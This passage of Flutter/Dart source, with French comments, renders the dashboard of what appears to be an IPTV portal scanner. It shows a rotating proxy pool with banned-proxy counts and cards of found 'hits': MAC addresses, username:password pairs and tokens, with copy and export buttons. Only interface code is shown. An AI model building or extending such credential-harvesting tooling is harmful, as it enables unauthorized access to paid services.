          color: kBgInner,
          borderRadius: BorderRadius.circular(6),
          border: Border(left: BorderSide(color: col, width: 2.5)),
        ),
        padding: const EdgeInsets.symmetric(horizontal: 6),
        child: Row(mainAxisAlignment: MainAxisAlignment.spaceBetween, children: [
          Text('#${i + 1}',
              style: const TextStyle(color: Color(0xFF6A6A7A), fontSize: 9, fontFamily: 'monospace')),
          Flexible(child: Text(label,
              overflow: TextOverflow.ellipsis,
              style: TextStyle(color: col, fontSize: 10, fontWeight: FontWeight.w500, fontFamily: 'monospace'))),
        ]),
      ),
    );
  }

  // ── Panneau PROXYS ─────────────────────────────────────────────────────────
  /// v6.9.56 — Refonte COCKPIT PRO du panneau PROXYS : même esthétique que
  /// les 3 autres sections (fond unifié, palette 3 rôles, chips compacts).
  Widget _buildProxiesPanel() {
    const kBg = Color(0xFF0C0C1A);
    const kBgInner = Color(0xFF11111C);
    const kMuted = Color(0xFF6A6A7A);
    final kInfo = ThemeProvider.instance.current.cockInfo;
    final kResult = ThemeProvider.instance.current.cockResult;
    final kWarn = ThemeProvider.instance.current.cockWarn;
    final kBad = ThemeProvider.instance.current.cockBad;
    final pm = widget.proxyManager;
    final last = pm.lastUsed;

    return Container(
      padding: const EdgeInsets.fromLTRB(12, 12, 12, 12),
      decoration: BoxDecoration(
        color: kBg,
        borderRadius: BorderRadius.circular(12),
        border: Border.all(color: Colors.white.withValues(alpha: 0.06)),
      ),
      child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
        // En-tête
        Row(children: [
          Text(t('dash_pool_proxys'),
              style: TextStyle(color: kMuted, fontSize: 10, letterSpacing: 1.2, fontWeight: FontWeight.w500)),
          const Spacer(),
          Text('${pm.total} ${t('dash_total_lbl')}  ·  ${_formatBytes(_scanner.totalBytesDownloaded)}',
              style: const TextStyle(color: Color(0xFFA0A0B0), fontSize: 10, fontFamily: 'monospace')),
        ]),
        const SizedBox(height: 10),

        // Chips compacts : actifs / morts / bannis / usés
        Row(children: [
          Expanded(child: _resultChip('${pm.activeCount}', t('dash_active_lbl'), kResult, kBgInner)),
          if (pm.deadCount > 0) ...[
            const SizedBox(width: 4),
            Expanded(child: _resultChip('${pm.deadCount}', t('dash_dead_lbl'), kBad, kBgInner)),
          ],
          if (pm.blacklistedCount > 0) ...[
            const SizedBox(width: 4),
            Expanded(child: _resultChip('${pm.blacklistedCount}', t('dash_banned_lbl'), kWarn, kBgInner)),
          ],
          if (pm.cooledDownCount > 0) ...[
            const SizedBox(width: 4),
            Expanded(child: _resultChip('${pm.cooledDownCount}', t('dash_cooldown_lbl'), const Color(0xFF00B8D4), kBgInner)),
          ],
          const SizedBox(width: 4),
          Expanded(child: _resultChip('${pm.usedCount}', t('dash_used_lbl'), kInfo, kBgInner)),
        ]),

        // Proxy en cours d'utilisation
        if (last != null) ...[
          const SizedBox(height: 8),
          Container(
            padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 8),
            decoration: BoxDecoration(color: kBgInner, borderRadius: BorderRadius.circular(6)),
            child: Row(children: [
              Icon(Icons.swap_horiz, color: kMuted, size: 12),
              const SizedBox(width: 6),
              Expanded(child: Text(last,
                  maxLines: 1, overflow: TextOverflow.ellipsis,
                  style: const TextStyle(color: Color(0xFFD0D0D8), fontSize: 11, fontFamily: 'monospace'))),
            ]),
          ),
        ],
      ]),
    );
  }

  // ── Boutons Pause / Stop / Reset ───────────────────────────────────────────
  Widget _buildControlButtons() {
    return Row(children: [
      Expanded(
        child: OutlinedButton.icon(
          icon: Icon(_isPaused ? Icons.play_arrow : Icons.pause, size: 16),
          label: Text(_isPaused ? 'Reprendre' : 'Pause', style: const TextStyle(fontSize: 12)),
          style: OutlinedButton.styleFrom(foregroundColor: Colors.orangeAccent, side: const BorderSide(color: Colors.orangeAccent), padding: const EdgeInsets.symmetric(vertical: 8)),
          onPressed: _isScanning ? () => setState(() => _isPaused = !_isPaused) : null,
        ),
      ),
      const SizedBox(width: 6),
      Expanded(
        child: OutlinedButton.icon(
          icon: const Icon(Icons.stop_circle_outlined, size: 16),
          label: Text(t('dash_stop'), style: const TextStyle(fontSize: 12)),
          style: OutlinedButton.styleFrom(foregroundColor: Colors.redAccent, side: const BorderSide(color: Colors.redAccent), padding: const EdgeInsets.symmetric(vertical: 8)),
          onPressed: _isScanning ? _stopScan : null,
        ),
      ),
      const SizedBox(width: 6),
      Expanded(
        child: OutlinedButton.icon(
          icon: const Icon(Icons.refresh, size: 16),
          label: Text(t('reset'), style: const TextStyle(fontSize: 12)),
          style: OutlinedButton.styleFrom(foregroundColor: Colors.cyanAccent, side: const BorderSide(color: Colors.cyanAccent), padding: const EdgeInsets.symmetric(vertical: 8)),
          onPressed: _resetScan,
        ),
      ),
    ]);
  }

  // ── Bouton Check Expiry ────────────────────────────────────────────────────
  Widget _buildCheckExpiry() {
    if (_isScanning || !_foundHits.any((h) => h['type'] == 'mag' && (h['exp'] == 'Inconnu' || h['exp'] == null || h['exp'] == ''))) {
      return const SizedBox.shrink();
    }
    return Padding(
      padding: const EdgeInsets.only(top: 8),
      child: GestureDetector(
        onTap: _checkExpiryRunning ? null : _recheckAllExpiry,
        child: Container(
          padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 7),
          decoration: BoxDecoration(
            color: Colors.amber.withValues(alpha: 0.08),
            border: Border.all(color: Colors.amber.withValues(alpha: 0.5)),
            borderRadius: BorderRadius.circular(8),
          ),
          child: Row(children: [
            _checkExpiryRunning
                ? const SizedBox(width: 14, height: 14, child: CircularProgressIndicator(strokeWidth: 1.5, color: Colors.amber))
                : const Icon(Icons.search, color: Colors.amber, size: 14),
            const SizedBox(width: 8),
            Text(
              _checkExpiryRunning ? 'Récupération des dates en cours…' : '🔍 Relancer Check Expiry (dates inconnues)',
              style: const TextStyle(color: Colors.amber, fontSize: 11),
            ),
          ]),
        ),
      ),
    );
  }

  // ── Liste des hits ─────────────────────────────────────────────────────────
  // v6.9.67 — Applique une mutation d'état des filtres de hits : met à jour le
  // dashboard ET, si la page Hits dédiée est ouverte, la rebâtit.
  void _hitsSetState(void Function() fn) {
    setState(fn);
    _hitsSetInner?.call(() {});
  }

  /// v6.9.67 — Carte compacte sur le dashboard : compteur + aperçu du dernier
  /// hit + bouton qui ouvre la page Hits dédiée (plus de liste tassée en bas).
  Widget _buildHitsEntry() {
    if (_foundHits.isEmpty) return const SizedBox.shrink();
    const kBgInner = Color(0xFF11111C);
    const kMuted = Color(0xFF6A6A7A);
    final kInfo = ThemeProvider.instance.current.cockInfo;
    final kResult = ThemeProvider.instance.current.cockResult;
    final last = _foundHits.last;
    final isMag = last['type'] == 'mag';
    final lastName = isMag ? '${last['mac'] ?? ''}' : '${last['user'] ?? ''} : ${last['pass'] ?? ''}';
    final lastType = isMag ? 'MAG' : (last['hit_type']?.toString() ?? 'XTREAM');

    return Container(
      padding: const EdgeInsets.fromLTRB(12, 12, 12, 12),
      decoration: BoxDecoration(
        color: const Color(0xFF0C0C1A),
        borderRadius: BorderRadius.circular(12),
        border: Border.all(color: Colors.white.withValues(alpha: 0.06)),
      ),
      child: Column(crossAxisAlignment: CrossAxisAlignment.stretch, children: [
        Row(children: [
          Icon(Icons.verified, color: kResult, size: 15),
          const SizedBox(width: 6),
          Text(t('hits_found'),
              style: TextStyle(color: kResult, fontSize: 12, fontWeight: FontWeight.w500)),
          const SizedBox(width: 6),
          Container(
            padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 1),
            decoration: BoxDecoration(color: kResult.withValues(alpha: 0.15), borderRadius: BorderRadius.circular(10)),
            child: Text('${_foundHits.length}',
                style: TextStyle(color: kResult, fontSize: 11, fontFamily: 'monospace')),
          ),
        ]),
        const SizedBox(height: 10),
        // Aperçu du dernier hit (cliquable → page)
        InkWell(
          onTap: _openHitsPage,
          child: Container(
            padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 8),
            decoration: BoxDecoration(
              color: kBgInner,
              borderRadius: BorderRadius.circular(6),
              border: Border(left: BorderSide(color: isMag ? const Color(0xFF2E6FEB) : kResult, width: 2)),
            ),
            child: Row(children: [
              Container(
                padding: const EdgeInsets.symmetric(horizontal: 6, vertical: 1),
                decoration: BoxDecoration(color: isMag ? const Color(0xFF2E6FEB) : const Color(0xFF128a4e), borderRadius: BorderRadius.circular(3)),
                child: Text(lastType, style: const TextStyle(color: Colors.white, fontSize: 8, fontWeight: FontWeight.bold)),
              ),
              const SizedBox(width: 6),
              Expanded(child: Text(lastName, maxLines: 1, overflow: TextOverflow.ellipsis,
                  style: const TextStyle(color: Color(0xFFD0D0D8), fontSize: 11, fontFamily: 'monospace'))),
              const SizedBox(width: 6),
              Text(t('dash_hit_latest'), style: const TextStyle(color: kMuted, fontSize: 9)),
            ]),
          ),
        ),
        const SizedBox(height: 10),
        // Bouton : voir tous les hits
        InkWell(
          onTap: _openHitsPage,
          borderRadius: BorderRadius.circular(8),
          child: Container(
            padding: const EdgeInsets.symmetric(vertical: 11),
            alignment: Alignment.center,
            decoration: BoxDecoration(
              color: kInfo.withValues(alpha: 0.1),
              borderRadius: BorderRadius.circular(8),
              border: Border.all(color: kInfo.withValues(alpha: 0.4)),
            ),
            child: Row(mainAxisSize: MainAxisSize.min, children: [
              Icon(Icons.grid_view_rounded, color: kInfo, size: 16),
              const SizedBox(width: 6),
              Text(t('dash_view_hits').replaceAll('%1\$s', '${_foundHits.length}'),
                  style: TextStyle(color: kInfo, fontSize: 13, fontWeight: FontWeight.w500)),
              const SizedBox(width: 4),
              Icon(Icons.arrow_forward, color: kInfo, size: 15),
            ]),
          ),
        ),
      ]),
    );
  }

  /// v6.9.67 — Ouvre la page Hits dédiée : réutilise _buildHitsSection en pleine
  /// hauteur, avec filtres au large. Son setState est branché via _hitsSetInner.
  void _openHitsPage() {
    if (_foundHits.isEmpty) return;
    Navigator.push(context, MaterialPageRoute(builder: (_) {
      return StatefulBuilder(builder: (ctx, setInner) {
        _hitsSetInner = setInner;
        return Scaffold(
          backgroundColor: const Color(0xFF0A0A14),
          appBar: AppBar(
            backgroundColor: const Color(0xFF0C0C1A),
            iconTheme: const IconThemeData(color: Color(0xFFD0D0D8)),
            title: Row(children: [
              Icon(Icons.verified, color: ThemeProvider.instance.current.cockResult, size: 18),
              const SizedBox(width: 8),
              Text(t('hits_found'),
                  style: TextStyle(color: ThemeProvider.instance.current.cockResult, fontSize: 15, fontWeight: FontWeight.w500)),
              const SizedBox(width: 6),
              Text('${_filteredHits.length}/${_foundHits.length}',
                  style: const TextStyle(color: Color(0xFFA0A0B0), fontSize: 12, fontFamily: 'monospace')),
            ]),
            actions: [
              IconButton(
                tooltip: t('dash_export_title'),
                icon: const Icon(Icons.upload, color: Color(0xFF00E5FF), size: 20),
                onPressed: _foundHits.isEmpty ? null : _showExportSheet,
              ),
            ],
          ),
          body: Padding(
            padding: const EdgeInsets.fromLTRB(12, 4, 12, 8),
            child: _buildHitsSection(expand: true, inPage: true),
          ),
        );
      });
    })).then((_) => _hitsSetInner = null);
  }

  Widget _buildHitsSection({bool expand = false, bool inPage = false}) {
    if (_foundHits.isEmpty) return const SizedBox.shrink();
    final flat = _filteredHits;
    final listView = _groupByPortal
        ? _buildGroupedHits(flat)
        : ListView.builder(
            itemCount: flat.length,
            itemBuilder: (context, index) => _buildHitCard(flat[flat.length - 1 - index]),
          );

    return _buildHitsHeader(expand, inPage, listView);
  }

  Widget _buildHitCard(Map<String, dynamic> hit) {
        final isMag = hit['type'] == 'mag';
        final displayName = isMag ? '${hit['mac']}' : '${hit['user']} : ${hit['pass']}';
        final hitType = isMag ? 'MAG' : (hit['hit_type']?.toString() ?? 'XTREAM');
        final live = hit['live']?.toString() ?? '0';
        final vod = hit['vod']?.toString() ?? '0';
        final series = hit['series']?.toString() ?? '0';
        final cardLiveCats = hit['live_cats'] as List? ?? [];
        final magUser = isMag ? hit['user']?.toString() : null;
        final magPass = isMag ? hit['pass']?.toString() : null;
        final hitToken = isMag ? (hit['token']?.toString() ?? '') : '';
        final Color accentBar;
        final String hitT = isMag ? 'MAG' : (hit['hit_type']?.toString() ?? 'XTREAM');
        if (isMag) {
          accentBar = Colors.blue;
        } else if (hitT == 'FULL' || hitT == 'XTREAM') {
          accentBar = Colors.greenAccent;
        } else if (hitT.contains('LIVE')) {
          accentBar = Colors.cyanAccent;
        } else if (hitT.contains('VOD')) {
          accentBar = Colors.purpleAccent;
        } else {
          accentBar = Colors.orangeAccent;
        }
        return GestureDetector(
          onLongPress: () => _showHitActions(hit),
          child: Card(
            color: accentBar.withValues(alpha: 0.06),
            shape: RoundedRectangleBorder(
              borderRadius: BorderRadius.circular(8),
              side: BorderSide(color: accentBar.withValues(alpha: 0.25)),
            ),
            child: IntrinsicHeight(
              child: Row(children: [
                Container(
                  width: 4,
                  decoration: BoxDecoration(
                    color: accentBar,
                    borderRadius: const BorderRadius.only(topLeft: Radius.circular(8), bottomLeft: Radius.circular(8)),
                  ),
                ),
                Expanded(child: Padding(
                  padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 8),
                  child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
                    Row(children: [
                      Container(
                        padding: const EdgeInsets.symmetric(horizontal: 6, vertical: 2),
                        decoration: BoxDecoration(color: isMag ? Colors.blue : Colors.deepPurple, borderRadius: BorderRadius.circular(4)),
                        child: Text(hitType, style: const TextStyle(color: Colors.white, fontSize: 9, fontWeight: FontWeight.bold)),
                      ),
                      ..._tierBadgeWidgets(hit),
                      ..._healthBadgeWidgets(hit),
                      const SizedBox(width: 8),
                      Expanded(
                        child: GestureDetector(
                          onTap: () {
                            final creds = isMag ? (hit['mac']?.toString() ?? '') : '${hit['user'] ?? ''}:${hit['pass'] ?? ''}';
                            Clipboard.setData(ClipboardData(text: creds));
                            ScaffoldMessenger.of(context).showSnackBar(const SnackBar(content: Text('✓ Copié'), duration: Duration(seconds: 1), backgroundColor: Colors.green));
                          },
                          child: Text(displayName, style: const TextStyle(fontWeight: FontWeight.bold, fontSize: 13, color: Colors.white), overflow: TextOverflow.ellipsis),
                        ),
                      ),
                      const SizedBox(width: 8),
                      GestureDetector(
                        onTap: () => Navigator.push(context, MaterialPageRoute(builder: (_) => PlayerScreen(hit: hit, language: widget.language))),
                        child: Container(
                          padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 6),
                          decoration: BoxDecoration(
                            gradient: const LinearGradient(colors: [Color(0xFF005C2E), Color(0xFF00A854)]),
                            borderRadius: BorderRadius.circular(6),
                            boxShadow: [BoxShadow(color: Colors.greenAccent.withValues(alpha: 0.25), blurRadius: 6)],
                          ),
                          child: const Row(mainAxisSize: MainAxisSize.min, children: [
                            Icon(Icons.play_arrow_rounded, color: Colors.white, size: 18),
                            SizedBox(width: 3),
                            Text('LIRE', style: TextStyle(color: Colors.white, fontSize: 10, fontWeight: FontWeight.bold)),
                          ]),
                        ),
                      ),
                      const SizedBox(width: 6),
                      GestureDetector(
                        onTap: () => _showHitDetail(hit),
                        child: Container(
                          padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 6),
                          decoration: BoxDecoration(color: Colors.white10, borderRadius: BorderRadius.circular(6), border: Border.all(color: Colors.white24, width: 0.6)),
                          child: const Icon(Icons.info_outline, color: Colors.white54, size: 16),
                        ),
                      ),
                    ]),
                    const SizedBox(height: 6),
                    if (magUser != null || magPass != null)
                      Container(
                        margin: const EdgeInsets.only(bottom: 4),
                        padding: const EdgeInsets.symmetric(horizontal: 6, vertical: 3),
                        decoration: BoxDecoration(color: Colors.cyan.withValues(alpha: 0.08), borderRadius: BorderRadius.circular(4), border: Border.all(color: Colors.cyan.withValues(alpha: 0.3))),
                        child: Row(children: [
                          const Icon(Icons.vpn_key, size: 11, color: Colors.cyanAccent),
                          const SizedBox(width: 4),
                          Expanded(child: Text('${magUser ?? '-'}  :  ${magPass ?? '-'}', style: const TextStyle(fontFamily: 'monospace', fontSize: 11, color: Colors.cyanAccent), overflow: TextOverflow.ellipsis)),
                        ]),
                      ),
                    if (hitToken.isNotEmpty)
                      GestureDetector(
                        onTap: () {
                          Clipboard.setData(ClipboardData(text: hitToken));
                          ScaffoldMessenger.of(context).showSnackBar(SnackBar(content: Text(t('dash_token_copied')), duration: const Duration(seconds: 1), backgroundColor: Colors.orange));
                        },
                        child: Container(
                          margin: const EdgeInsets.only(bottom: 4),
                          padding: const EdgeInsets.symmetric(horizontal: 6, vertical: 3),
                          decoration: BoxDecoration(color: Colors.orange.withValues(alpha: 0.08), borderRadius: BorderRadius.circular(4), border: Border.all(color: Colors.orange.withValues(alpha: 0.4))),
                          child: Row(children: [
                            const Icon(Icons.token, size: 11, color: Colors.orangeAccent),
                            const SizedBox(width: 4),
                            const Text('TOKEN : ', style: TextStyle(color: Colors.orangeAccent, fontSize: 10, fontWeight: FontWeight.bold)),
                            Expanded(child: Text(hitToken, style: const TextStyle(fontFamily: 'monospace', fontSize: 10, color: Colors.orange), overflow: TextOverflow.ellipsis)),
                            const SizedBox(width: 4),
                            const Icon(Icons.copy, size: 10, color: Colors.orange),
                          ]),
                        ),
                      ),
                    Row(children: [
                      Text('⏳ ${t('lbl_expire')}: ${hit['exp'] ?? '?'}', style: const TextStyle(color: Colors.orangeAccent, fontSize: 11)),
                      ...() {
                        final d = _expiryDaysLeft(hit['exp']?.toString());
                        if (d == null) return const <Widget>[];
                        final expired = d <= 0;
                        if (!expired && d > 30) return const <Widget>[];
                        final c = expired ? Colors.redAccent : Colors.orangeAccent;
                        final label = expired ? t('dash_expired') : 'J-$d';
                        return [
                          const SizedBox(width: 6),
                          Container(
                            padding: const EdgeInsets.symmetric(horizontal: 5, vertical: 1),
                            decoration: BoxDecoration(
                              color: c.withValues(alpha: 0.15),
                              borderRadius: BorderRadius.circular(3),
                              border: Border.all(color: c.withValues(alpha: 0.5), width: 0.7),
                            ),
                            child: Text('⚠ $label',
                                style: TextStyle(color: c, fontSize: 9, fontWeight: FontWeight.bold)),
                          ),
                        ];
                      }(),
                      if ((hit['country'] ?? '').toString().isNotEmpty) ...[
                        const SizedBox(width: 8),
                        Text('${hit['country']}', style: const TextStyle(fontSize: 11)),
                      ],
                    ]),
                    Builder(builder: (_) {
                      final prog = _expiryProgress(hit['exp']?.toString());
                      if (prog == 0) return const SizedBox.shrink();
                      return Padding(
                        padding: const EdgeInsets.only(top: 5),
                        child: ClipRRect(
                          borderRadius: BorderRadius.circular(2),
                          child: LinearProgressIndicator(value: prog, minHeight: 3, backgroundColor: Colors.white.withValues(alpha: 0.07), valueColor: AlwaysStoppedAnimation<Color>(_expiryColor(prog))),
                        ),
                      );
                    }),
                    Row(children: [
                      if ((int.tryParse(live) ?? 0) > 0) _miniStatBadge('📺', live, Colors.cyanAccent),
                      if ((int.tryParse(vod) ?? 0) > 0) ...[const SizedBox(width: 4), _miniStatBadge('🎬', vod, Colors.purpleAccent)],
                      if ((int.tryParse(series) ?? 0) > 0) ...[const SizedBox(width: 4), _miniStatBadge('📼', series, Colors.orangeAccent)],
                      const Spacer(),
                      if ((hit['host'] ?? '').toString().isNotEmpty)
                        Flexible(child: Text((hit['host']!.toString()).replaceFirst(RegExp(r'^https?://'), ''), style: const TextStyle(color: Colors.white24, fontSize: 9, fontFamily: 'monospace'), overflow: TextOverflow.ellipsis, textAlign: TextAlign.right)),
                    ]),
                    // v6.9.69 — Tags langues détectés, visibles et chips cyan.
                    Builder(builder: (_) {
                      final countryMap = _detectCountries(cardLiveCats);
                      if (countryMap.isEmpty) return const SizedBox.shrink();
                      final entries = countryMap.entries.take(6).toList();
                      final remaining = countryMap.length - entries.length;
                      return Padding(
                        padding: const EdgeInsets.only(top: 6),
                        child: Wrap(spacing: 4, runSpacing: 3, children: [
                          ...entries.map((e) => Container(
                            padding: const EdgeInsets.symmetric(horizontal: 7, vertical: 2),
                            decoration: BoxDecoration(
                              color: Colors.cyan.withValues(alpha: 0.15),
                              borderRadius: BorderRadius.circular(10),
                              border: Border.all(color: Colors.cyanAccent.withValues(alpha: 0.4), width: 0.5),
                            ),
                            child: Text('${e.key} · ${e.value}',
                              style: const TextStyle(color: Colors.cyanAccent, fontSize: 9, fontWeight: FontWeight.w500)),
                          )),
                          if (remaining > 0)
                            Container(
                              padding: const EdgeInsets.symmetric(horizontal: 7, vertical: 2),
                              decoration: BoxDecoration(color: Colors.white.withValues(alpha: 0.05), borderRadius: BorderRadius.circular(10)),
                              child: Text('+$remaining', style: const TextStyle(color: Colors.white54, fontSize: 9)),
                            ),
                        ]),
                      );
                    }),
                  ]),
                )),
              ]),
            ),
          ),
        );
  }

  /// Vue groupée par portail : un en-tête repliable par serveur avec compteur.
  Widget _buildGroupedHits(List<Map<String, dynamic>> hits) {
    final groups = <String, List<Map<String, dynamic>>>{};
    for (final h in hits) {
      final host = (h['host'] ?? widget.server).toString().replaceFirst(RegExp(r'^https?://'), '');
      (groups[host] ??= []).add(h);
    }
    final entries = groups.entries.toList()
      ..sort((a, b) => b.value.length.compareTo(a.value.length));
    return ListView.builder(
      itemCount: entries.length,
      itemBuilder: (context, i) {
        final e = entries[i];
        final collapsed = _collapsedPortals.contains(e.key);
        return Column(crossAxisAlignment: CrossAxisAlignment.stretch, children: [
          GestureDetector(
            onTap: () => _hitsSetState(() {
              if (collapsed) {
                _collapsedPortals.remove(e.key);
              } else {
                _collapsedPortals.add(e.key);
              }
            }),
            child: Container(
              margin: const EdgeInsets.only(top: 6, bottom: 2),
              padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 8),
              decoration: BoxDecoration(
                color: Colors.white.withValues(alpha: 0.05),
                borderRadius: BorderRadius.circular(6),
                border: Border.all(color: Colors.white12, width: 0.6),
              ),
              child: Row(children: [
                Icon(collapsed ? Icons.chevron_right : Icons.expand_more, size: 18, color: Colors.white54),
                const SizedBox(width: 6),
                const Icon(Icons.dns, size: 13, color: Colors.cyanAccent),
                const SizedBox(width: 6),
                Expanded(child: Text(e.key,
                    style: const TextStyle(color: Colors.white, fontSize: 12, fontWeight: FontWeight.bold, fontFamily: 'monospace'),
                    overflow: TextOverflow.ellipsis)),
                const SizedBox(width: 8),
                Container(
                  padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 2),
                  decoration: BoxDecoration(color: Colors.cyan.withValues(alpha: 0.15), borderRadius: BorderRadius.circular(10)),
                  child: Text('${e.value.length} ${t('dash_hits_count')}',
                      style: const TextStyle(color: Colors.cyanAccent, fontSize: 10, fontWeight: FontWeight.bold)),
                ),
              ]),
            ),
          ),
          if (!collapsed) ...e.value.reversed.map((h) => _buildHitCard(h)),
        ]);
      },
    );
  }

  Widget _buildHitsHeader(bool expand, bool inPage, Widget listView) {
    return Column(crossAxisAlignment: CrossAxisAlignment.stretch, children: [
      if (!inPage) const SizedBox(height: 8),
      // Barre de recherche (portail, pays, MAC, user/pass, bouquets) — v6.9.74
      Padding(
        padding: const EdgeInsets.only(bottom: 6),
        child: SizedBox(
          height: 36,
          child: TextField(
            controller: _hitSearchCtrl,
            style: const TextStyle(color: Colors.white, fontSize: 12),
            cursorColor: Colors.cyanAccent,
            decoration: InputDecoration(
              isDense: true,
              prefixIcon: const Icon(Icons.search, size: 16, color: Colors.white38),
              prefixIconConstraints: const BoxConstraints(minWidth: 34, minHeight: 36),
              hintText: t('dash_search_hint'),
              hintStyle: const TextStyle(color: Colors.white30, fontSize: 11),
              filled: true,
              fillColor: Colors.white.withValues(alpha: 0.05),
              contentPadding: const EdgeInsets.symmetric(vertical: 8),
              enabledBorder: OutlineInputBorder(
                  borderRadius: BorderRadius.circular(8),
                  borderSide: const BorderSide(color: Colors.white12)),
              focusedBorder: OutlineInputBorder(
                  borderRadius: BorderRadius.circular(8),
                  borderSide: const BorderSide(color: Colors.cyanAccent, width: 0.8)),
              suffixIcon: _hitSearch.isEmpty
                  ? null
                  : GestureDetector(
                      onTap: () {
                        _hitSearchCtrl.clear();
                        _hitsSetState(() => _hitSearch = '');
                      },
                      child: const Icon(Icons.close, size: 16, color: Colors.white38),
                    ),
            ),
            onChanged: (v) => _hitsSetState(() => _hitSearch = v),
          ),
        ),
      ),
      Row(children: [
        const Icon(Icons.verified, color: Colors.green, size: 16),
        const SizedBox(width: 6),
        Text("${t('hits_found')} (${_filteredHits.length}/${_foundHits.length})", style: const TextStyle(color: Colors.green, fontWeight: FontWeight.bold, fontSize: 12)),
        const Spacer(),
        GestureDetector(
          onTap: () => _hitsSetState(() => _smartBouquetOnly = !_smartBouquetOnly),
          child: Container(
            padding: const EdgeInsets.symmetric(horizontal: 7, vertical: 3),
            decoration: BoxDecoration(
              color: _smartBouquetOnly ? Colors.purple.withValues(alpha: 0.2) : Colors.transparent,
              borderRadius: BorderRadius.circular(6),
              border: Border.all(color: _smartBouquetOnly ? Colors.purpleAccent : Colors.white24, width: 0.6),
            ),
            child: Text('★ Smart', style: TextStyle(fontSize: 10, color: _smartBouquetOnly ? Colors.purpleAccent : Colors.white38)),
          ),
        ),
      ]),
      const SizedBox(height: 4),
      SizedBox(
        height: 28,
        child: ListView(scrollDirection: Axis.horizontal, children: _kLangFilters.map((f) {
          final active = _hitLangFilters.contains(f);
          return GestureDetector(
            onTap: () => _hitsSetState(() {
              if (f == 'ALL') {
                _hitLangFilters = {'ALL'};
              } else {
                _hitLangFilters.remove('ALL');
                if (active) {
                  _hitLangFilters.remove(f);
                  if (_hitLangFilters.isEmpty) _hitLangFilters.add('ALL');
                } else {
                  _hitLangFilters.add(f);
                }
              }
            }),
            child: Container(
              margin: const EdgeInsets.only(right: 5),
              padding: const EdgeInsets.symmetric(horizontal: 9, vertical: 4),
              decoration: BoxDecoration(
                color: active ? Colors.cyan.withValues(alpha: 0.2) : Colors.white.withValues(alpha: 0.04),
                borderRadius: BorderRadius.circular(6),
                border: Border.all(color: active ? Colors.cyanAccent : Colors.white24, width: 0.6),
              ),
              child: Text(f, style: TextStyle(fontSize: 10, color: active ? Colors.cyanAccent : Colors.white38, fontWeight: active ? FontWeight.bold : FontWeight.normal)),
            ),
          );
        }).toList()),
      ),
      const SizedBox(height: 4),
      Row(children: [
        GestureDetector(
          onTap: _showSortPicker,
          child: Container(
            padding: const EdgeInsets.symmetric(horizontal: 7, vertical: 3),
            decoration: BoxDecoration(
              color: _hitSortOrder != 'default' ? Colors.amber.withValues(alpha: 0.15) : Colors.transparent,
              borderRadius: BorderRadius.circular(6),
              border: Border.all(color: _hitSortOrder != 'default' ? Colors.amber : Colors.white24, width: 0.6),
            ),
            child: Row(mainAxisSize: MainAxisSize.min, children: [
              Icon(Icons.sort, size: 10, color: _hitSortOrder != 'default' ? Colors.amber : Colors.white38),
              const SizedBox(width: 3),
              Text(_hitSortLabel(_hitSortOrder),
                style: TextStyle(fontSize: 10, color: _hitSortOrder != 'default' ? Colors.amber : Colors.white38)),
              Icon(Icons.arrow_drop_down, size: 12, color: _hitSortOrder != 'default' ? Colors.amber : Colors.white38),
            ]),
          ),
        ),
        const SizedBox(width: 5),
        GestureDetector(
          onTap: () => _hitsSetState(() => _dedupByHost = !_dedupByHost),
          child: Container(
            padding: const EdgeInsets.symmetric(horizontal: 7, vertical: 3),
            decoration: BoxDecoration(
              color: _dedupByHost ? Colors.green.withValues(alpha: 0.15) : Colors.transparent,
              borderRadius: BorderRadius.circular(6),
              border: Border.all(color: _dedupByHost ? Colors.greenAccent : Colors.white24, width: 0.6),
            ),
            child: Text('1/host', style: TextStyle(fontSize: 10, color: _dedupByHost ? Colors.greenAccent : Colors.white38)),
          ),
        ),
        const SizedBox(width: 5),
        GestureDetector(
          onTap: () => _hitsSetState(() => _expireSoonOnly = !_expireSoonOnly),
          child: Container(
            padding: const EdgeInsets.symmetric(horizontal: 7, vertical: 3),
            decoration: BoxDecoration(
              color: _expireSoonOnly ? Colors.orange.withValues(alpha: 0.18) : Colors.transparent,
              borderRadius: BorderRadius.circular(6),
              border: Border.all(color: _expireSoonOnly ? Colors.orangeAccent : Colors.white24, width: 0.6),
            ),
            child: Text('⏰ ${t('dash_filter_expsoon')}',
                style: TextStyle(fontSize: 10, color: _expireSoonOnly ? Colors.orangeAccent : Colors.white38)),
          ),
        ),
        const SizedBox(width: 5),
        GestureDetector(
          onTap: () => _hitsSetState(() => _groupByPortal = !_groupByPortal),
          child: Container(
            padding: const EdgeInsets.symmetric(horizontal: 7, vertical: 3),
            decoration: BoxDecoration(
              color: _groupByPortal ? Colors.cyan.withValues(alpha: 0.18) : Colors.transparent,
              borderRadius: BorderRadius.circular(6),
              border: Border.all(color: _groupByPortal ? Colors.cyanAccent : Colors.white24, width: 0.6),
            ),
            child: Text('🗂 ${t('dash_group_portal')}',
                style: TextStyle(fontSize: 10, color: _groupByPortal ? Colors.cyanAccent : Colors.white38)),
          ),
        ),
        const Spacer(),
        if (_banCount > 0)
          Container(
            padding: const EdgeInsets.symmetric(horizontal: 7, vertical: 3),
            decoration: BoxDecoration(color: Colors.red.withValues(alpha: 0.15), borderRadius: BorderRadius.circular(6), border: Border.all(color: Colors.redAccent, width: 0.6)),
            child: Text('🚫 $_banCount', style: const TextStyle(fontSize: 10, color: Colors.redAccent, fontWeight: FontWeight.bold)),
          ),
      ]),
      if (_foundHits.isNotEmpty) Row(children: [
        Text('Min Live:', style: const TextStyle(color: Colors.white38, fontSize: 10)),
        Expanded(child: Slider(
          value: _minLiveFilter.toDouble(), min: 0, max: 500, divisions: 50,
          activeColor: Colors.cyanAccent, inactiveColor: Colors.white12,
          label: _minLiveFilter == 0 ? 'Tous' : '$_minLiveFilter+',
          onChanged: (v) => _hitsSetState(() => _minLiveFilter = v.round()),
        )),
        Text('$_minLiveFilter', style: const TextStyle(color: Colors.cyanAccent, fontSize: 10)),
      ]),
      const SizedBox(height: 4),
      if (expand)
        Expanded(child: listView)
      else
